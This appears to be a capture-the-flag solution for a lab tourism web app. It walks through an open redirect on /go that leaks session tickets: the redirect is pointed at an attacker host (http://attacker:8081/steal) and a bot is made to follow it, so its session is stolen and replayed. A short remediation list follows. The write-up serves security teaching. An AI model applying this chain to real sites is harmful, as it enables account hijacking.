# Solution — Vice City Tourism

1. Sign in as `visitor@example.vc` / `visit1986`, click a partner: `GET /go?next=http://oceanview.partner.vc/offers` → `302 Location: ...offers?ticket=<your session>`.
2. `next` is not validated: `/go?next=http://attacker:8081/x` also redirects (the attacker box address is shown at `/attacker-console`).
3. `POST /report` with `url=http://tourism/go?next=http://attacker:8081/steal`.
4. The tour-desk bot opens it signed in → `/go` appends `ticket=<agent session>` → bot follows to the attacker box → `/attacker-console` lists `query: {"ticket":"RP{...}"}`. **Key 1 = that ticket.**
5. **Impact (Key 2):** `GET /me?ticket=RP{...}` → agent profile; server emits `impact.proven`.

## Remediation
- Allowlist redirect destinations (exact host match) or use signed redirect tokens.
- Never put session identifiers in URLs; use short-lived, audience-bound, one-time tickets exchanged server-side.
- Warn users on external hand-offs; set `Referrer-Policy: no-referrer`.
